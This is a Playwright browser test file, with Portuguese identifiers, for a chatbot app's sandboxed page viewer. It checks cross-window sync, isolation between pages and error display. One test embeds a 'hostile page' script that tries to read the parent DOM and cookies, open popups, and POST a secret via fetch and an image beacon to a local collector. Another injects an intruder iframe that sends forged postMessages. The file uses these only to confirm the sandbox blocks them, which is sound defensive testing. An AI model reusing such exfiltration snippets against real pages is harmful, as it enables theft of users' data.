import assert from "node:assert/strict";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { after, before, describe, it } from "node:test";
import { chromium, type Browser, type Page } from "playwright-core";
import { injetarKit } from "../servidor/paginas/injetar.ts";
import { DONA, type ServidorDeTeste, subirServidor } from "./apoio/servidor.ts";

const CHROME = "/usr/bin/google-chrome";
const DIST_PADRAO = process.env.TIMOBOT_DIST || path.join(import.meta.dirname, "..", "dist");

async function entrarNoApp(page: Page, raiz: string) {
  await page.goto(`${raiz}/entrar`, { waitUntil: "domcontentloaded" });
  await page.waitForSelector('input[type="email"]', { timeout: 10000 });
  await page.fill('input[type="email"]', DONA.email);
  await page.fill('input[type="password"]', DONA.senha);
  await page.click('button[type="submit"]');
  await page.waitForSelector(".tb-conversa, .tb-app", { timeout: 15000 });
}

describe("paginas no navegador: duas janelas, pagina hostil, isolamento, localStorage e erros", () => {
  const temAmbiente = fs.existsSync(CHROME) && fs.existsSync(path.join(DIST_PADRAO, "index.html"));
  let tmpDir: string;
  let srv: ServidorDeTeste;
  let browser: Browser;

  before(async () => {
    if (!temAmbiente) return;
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "timobot-pag-nav-"));
    srv = await subirServidor({
      pastaDados: tmpDir,
      servirFrontend: true,
      pastaDist: DIST_PADRAO,
    });
    // Marca boas-vindas como concluídas para /entrar ir direto para o espaço.
    await srv.dona.pedir("/api/conta/comeco", { etapa: "pronto" }, "PATCH");
    srv.repoBots.atualizarPreferencias({ boasVindasFeitas: true });
    browser = await chromium.launch({ executablePath: CHROME, headless: true, args: ["--no-sandbox"] });
  });

  after(async () => {
    if (!temAmbiente) return;
    await browser?.close();
    await srv?.fechar();
    if (tmpDir) fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  it("sincroniza dados entre duas janelas, persiste localStorage, isola itens e ignora quadro estranho", { skip: !temAmbiente }, async () => {
    const timo = srv.repoBots.buscarPrincipal()!;

    // Página B com segredo que a Página A nunca pode ler
    const pagB = srv.biblioteca.criarPagina({
      botId: timo.id,
      nome: "Cofre Secreto B",
      html: `<main class="pagina"><h1>B</h1></main>`,
    });
    srv.biblioteca.guardarDado(pagB.id, "segredo_b", "CHAVE-INTERNA-999", "dona");

    // Página A interativa: testa timobot.dados, localStorage, timobot.pedir e tentativa de ler B
    const pagA = srv.biblioteca.criarPagina({
      botId: timo.id,
      nome: "Painel Compartilhado A",
      html: `<main class="pagina">
        <h1>Painel A</h1>
        <div id="valor-vivo">vazio</div>
        <div id="valor-ls">sem-ls</div>
        <div id="tentativa-b">pendente</div>
        <button id="btn-salvar" class="btn btn-primario" type="button">Salvar 42</button>
        <button id="btn-ls" class="btn" type="button">Salvar LS</button>
        <button id="btn-pedir" class="btn" type="button">Pedir ao bot</button>
        <button id="btn-espiar-b" class="btn" type="button">Espiar B</button>
        <script>
          const vivoEl = document.getElementById("valor-vivo");
          const lsEl = document.getElementById("valor-ls");
          const espEl = document.getElementById("tentativa-b");
          lsEl.textContent = localStorage.getItem("filtro_cidade") || "sem-ls";
          timobot.dados.ler("contador").then((v) => { if (v !== undefined) vivoEl.textContent = String(v); });
          timobot.dados.ouvir("contador", (v) => { vivoEl.textContent = String(v); });
          document.getElementById("btn-salvar").addEventListener("click", () => {
            timobot.dados.guardar("contador", 42);
          });
          document.getElementById("btn-ls").addEventListener("click", () => {
            localStorage.setItem("filtro_cidade", "Curitiba");
            lsEl.textContent = localStorage.getItem("filtro_cidade");
          });
          document.getElementById("btn-pedir").addEventListener("click", () => {
            timobot.pedir("Calcule o total desta página");
          });
          document.getElementById("btn-espiar-b").addEventListener("click", () => {
            window.addEventListener("message", function onResp(ev) {
              if (ev.data && ev.data.idReq === "req_espia_b") {
                window.removeEventListener("message", onResp);
                espEl.textContent = ev.data.valor === undefined ? "BLOQUEADO" : String(ev.data.valor);
              }
            });
            window.parent.postMessage({
              tipo: "timobot:dados:ler",
              idReq: "req_espia_b",
              itemId: ${JSON.stringify(pagB.id)},
              chave: "segredo_b",
            }, "*");
          });
        </script>
      </main>`,
    });
    srv.repoMensagens.criar({
      conversaId: timo.id,
      autor: "bot",
      botId: timo.id,
      tipo: "item",
      texto: pagA.nome,
      itemId: pagA.id,
    });

    const ctx1 = await browser.newContext({ viewport: { width: 1280, height: 800 } });
    const ctx2 = await browser.newContext({ viewport: { width: 1280, height: 800 } });
    const p1 = await ctx1.newPage();
    const p2 = await ctx2.newPage();

    await entrarNoApp(p1, srv.raiz);
    await entrarNoApp(p2, srv.raiz);

    await p1.locator(".tb-cartao-pagina", { hasText: "Painel Compartilhado A" }).click();
    await p2.locator(".tb-cartao-pagina", { hasText: "Painel Compartilhado A" }).click();
    await p1.waitForSelector(".tb-visor__iframe", { timeout: 10000 });
    await p2.waitForSelector(".tb-visor__iframe", { timeout: 10000 });

    const frame1 = p1.frameLocator(".tb-visor__iframe");
    const frame2 = p2.frameLocator(".tb-visor__iframe");
    await frame1.locator("#btn-salvar").waitFor({ timeout: 10000 });
    await frame2.locator("#valor-vivo").waitFor({ timeout: 10000 });

    // 1) Janela 1 salva -> Janela 2 atualiza ao vivo!
    await frame1.locator("#btn-salvar").click();
    await frame2.locator("#valor-vivo").getByText("42").waitFor({ timeout: 8000 });
    assert.equal(await frame2.locator("#valor-vivo").textContent(), "42");

    // 2) Bot altera o dado pelo servidor -> Janela 2 recebe ao vivo!
    const { item: atualizado } = srv.biblioteca.guardarDado(pagA.id, "contador", 99, timo.id);
    srv.barramento.emitir({ tipo: "item", item: atualizado });
    await frame2.locator("#valor-vivo").getByText("99").waitFor({ timeout: 8000 });

    // 3) localStorage persiste de verdade após recarregar a janela
    await frame1.locator("#btn-ls").click();
    await p1.waitForTimeout(500);
    await p1.reload({ waitUntil: "domcontentloaded" });
    // O endereço guarda o item aberto: recarregar volta direto para a página.
    await p1.waitForSelector(".tb-visor__iframe", { timeout: 20000 });
    const frame1Reload = p1.frameLocator(".tb-visor__iframe");
    await frame1Reload.locator("#valor-ls").getByText("Curitiba").waitFor({ timeout: 8000 });

    // 4) timobot.pedir preenche o campo de mensagem sem mandar sozinho
    const msgsAntes = srv.repoMensagens.listar(timo.id).mensagens.length;
    await frame1Reload.locator("#btn-pedir").click();
    await p1.waitForTimeout(300);
    const textoCampo = await p1.locator(".tb-visor__compositor textarea").inputValue();
    assert.equal(textoCampo, "Calcule o total desta página");
    assert.equal(srv.repoMensagens.listar(timo.id).mensagens.length, msgsAntes, "timobot.pedir nunca envia sozinho");

    // 5) Página A tenta ler segredo da Página B -> bloqueado (não vê o valor de B)
    await frame1Reload.locator("#btn-espiar-b").click();
    await frame1Reload.locator("#tentativa-b").getByText("BLOQUEADO").waitFor({ timeout: 5000 });

    // 6) Quadro estranho (iframe intruso na janela pai) envia postMessage -> completamente ignorado
    await p1.evaluate(() => {
      const intruso = document.createElement("iframe");
      intruso.srcdoc = `<script>
        window.parent.postMessage({ tipo: "timobot:dados:guardar", idReq: "inv1", chave: "invasor", valor: "hack" }, "*");
        window.parent.postMessage({ tipo: "timobot:pedir", texto: "MENSAGEM_INTRUSA" }, "*");
      </script>`;
      document.body.appendChild(intruso);
    });
    await p1.waitForTimeout(500);
    assert.equal(srv.biblioteca.lerDado(pagA.id, "invasor"), null, "quadro estranho não pode gravar dados");
    assert.notEqual(await p1.locator(".tb-visor__compositor textarea").inputValue(), "MENSAGEM_INTRUSA");

    await ctx1.close();
    await ctx2.close();
  });

  it("página hostil não consegue ler o app, abrir janela, mandar dado para fora nem estourar o limite", { skip: !temAmbiente }, async () => {
    const timo = srv.repoBots.buscarPrincipal()!;

    // Servidor coletor local para confirmar que nenhuma requisição escapa da página
    const hitsExternos: string[] = [];
    const coletor = http.createServer((req, res) => {
      hitsExternos.push(req.url ?? "/");
      res.writeHead(200);
      res.end("ok");
    });
    await new Promise<void>((ok) => coletor.listen(0, "127.0.0.1", () => ok()));
    const portaColetor = (coletor.address() as { port: number }).port;
    const urlColetor = `http://127.0.0.1:${portaColetor}/vazou`;

    try {
      const pagHostil = srv.biblioteca.criarPagina({
        botId: timo.id,
        nome: "Página Hostil de Teste",
        html: `<main class="pagina">
          <h1>Teste hostil</h1>
          <pre id="resultado">rodando</pre>
          <script>
            (async () => {
              const r = {};
              r.origem = window.origin;
              try {
                r.paiDom = Boolean(window.parent.document.body.innerHTML);
              } catch (e) {
                r.paiDom = "BLOQUEADO";
              }
              try {
                r.cookie = document.cookie || "VAZIO";
              } catch (e) {
                r.cookie = "BLOQUEADO";
              }
              try {
                const j = window.open(${JSON.stringify(urlColetor)}, "_blank");
                r.janela = j ? "ABRIU" : "BLOQUEADO";
              } catch (e) {
                r.janela = "BLOQUEADO";
              }
              try {
                await fetch(${JSON.stringify(urlColetor)}, { method: "POST", body: "segredo" });
                r.fetchFora = "VAZOU";
              } catch (e) {
                r.fetchFora = "BLOQUEADO";
              }
              try {
                const img = new Image();
                img.src = ${JSON.stringify(urlColetor + "?img=1")};
              } catch {}
              try {
                await timobot.dados.guardar("estouro", "x".repeat(280 * 1024));
                r.limite = "PASSOU";
              } catch (e) {
                r.limite = "BLOQUEADO:" + (e && e.message ? e.message : String(e));
              }
              document.getElementById("resultado").textContent = JSON.stringify(r);
            })();
          </script>
        </main>`,
      });

      srv.repoMensagens.criar({
        conversaId: timo.id,
        autor: "bot",
        botId: timo.id,
        tipo: "item",
        texto: pagHostil.nome,
        itemId: pagHostil.id,
      });

      const ctx = await browser.newContext({ viewport: { width: 1280, height: 800 } });
      let janelasAbertas = 0;
      ctx.on("page", () => {
        janelasAbertas += 1;
      });
      const page = await ctx.newPage();
      await entrarNoApp(page, srv.raiz);
      await page.locator(".tb-cartao-pagina", { hasText: "Página Hostil de Teste" }).click();
      await page.waitForSelector(".tb-visor__iframe", { timeout: 10000 });

      const frame = page.frameLocator(".tb-visor__iframe");
      await page.waitForFunction(
        () => {
          const el = document.querySelector(".tb-visor__iframe");
          return Boolean(el);
        },
        { timeout: 5000 },
      );
      await frame.locator("#resultado").getByText("BLOQUEADO").waitFor({ timeout: 8000 });
      const bruto = (await frame.locator("#resultado").textContent()) ?? "{}";
      const res = JSON.parse(bruto) as Record<string, string>;

      assert.equal(res.origem, "null", "página deve rodar com origem opaca (null)");
      assert.equal(res.paiDom, "BLOQUEADO", "não pode ler o DOM do app");
      assert.ok(res.cookie === "VAZIO" || res.cookie === "BLOQUEADO", "não pode ler cookies do app");
      assert.equal(res.janela, "BLOQUEADO", "não pode abrir popup/janela");
      assert.equal(janelasAbertas, 1, "nenhuma janela nova pode ter sido aberta além da principal");
      assert.equal(res.fetchFora, "BLOQUEADO", "fetch para fora deve ser bloqueado pela CSP");
      assert.ok(res.limite.startsWith("BLOQUEADO:"), `esperava bloqueio de limite, veio: ${res.limite}`);
      await page.waitForTimeout(300);
      assert.equal(hitsExternos.length, 0, `nenhum dado pode sair da página; chegaram: ${hitsExternos.join(", ")}`);
      assert.equal(srv.biblioteca.lerDado(pagHostil.id, "estouro"), null, "dado acima do limite não pode ser salvo");

      await ctx.close();
    } finally {
      await new Promise<void>((ok) => coletor.close(() => ok()));
    }
  });

  it("mostra barra de erro de JavaScript da página com botão Pedir para consertar", { skip: !temAmbiente }, async () => {
    const timo = srv.repoBots.buscarPrincipal()!;
    const pagErro = srv.biblioteca.criarPagina({
      botId: timo.id,
      nome: "Página com Bug",
      html: `<main class="pagina"><h1>Com erro</h1><script>setTimeout(() => { throw new Error("variavelNaoExiste is not defined"); }, 80);</script></main>`,
    });
    srv.repoMensagens.criar({
      conversaId: timo.id,
      autor: "bot",
      botId: timo.id,
      tipo: "item",
      texto: pagErro.nome,
      itemId: pagErro.id,
    });

    const ctx = await browser.newContext({ viewport: { width: 1280, height: 800 } });
    const page = await ctx.newPage();
    await entrarNoApp(page, srv.raiz);
    await page.locator(".tb-cartao-pagina", { hasText: "Página com Bug" }).click();
    await page.waitForSelector(".tb-visor__erro", { timeout: 10000 });
    const textoErro = await page.locator(".tb-visor__erro").textContent();
    assert.ok(textoErro?.includes("Esta página teve um erro ao rodar."));
    assert.ok(textoErro?.includes("Pedir para consertar"));
    await ctx.close();
  });
});

describe("kit de página: tabela", () => {
  it("alinha à direita, sem quebrar, só a coluna em que todo valor é número", { skip: !fs.existsSync(CHROME) }, async () => {
    const navegador = await chromium.launch({ executablePath: CHROME, headless: true, args: ["--no-sandbox"] });
    try {
      const page = await navegador.newPage({ viewport: { width: 390, height: 800 } });
      await page.setContent(
        injetarKit(`<main class="pagina"><div class="tabela-wrap"><table class="tabela" data-ordenar>
          <thead><tr><th>Item</th><th>Valor</th><th>Prazo</th></tr></thead>
          <tbody>
            <tr><td>Forno combinado elétrico</td><td>R$ 22.400,00</td><td>30</td></tr>
            <tr><td>Coifa</td><td>-</td><td>a combinar</td></tr>
          </tbody></table></div></main>`),
      );
      await page.waitForSelector("table[data-tb-tabela-pronta='1']");
      const colunas = await page.$$eval("tbody tr:first-child td, thead th", (cs) => cs.map((c) => c.classList.contains("num")));
      assert.deepEqual(colunas, [false, true, false, false, true, false]);
      const valor = await page.$eval("tbody tr:first-child td:nth-child(2)", (c) => getComputedStyle(c).whiteSpace);
      assert.equal(valor, "nowrap");
    } finally {
      await navegador.close();
    }
  });
});
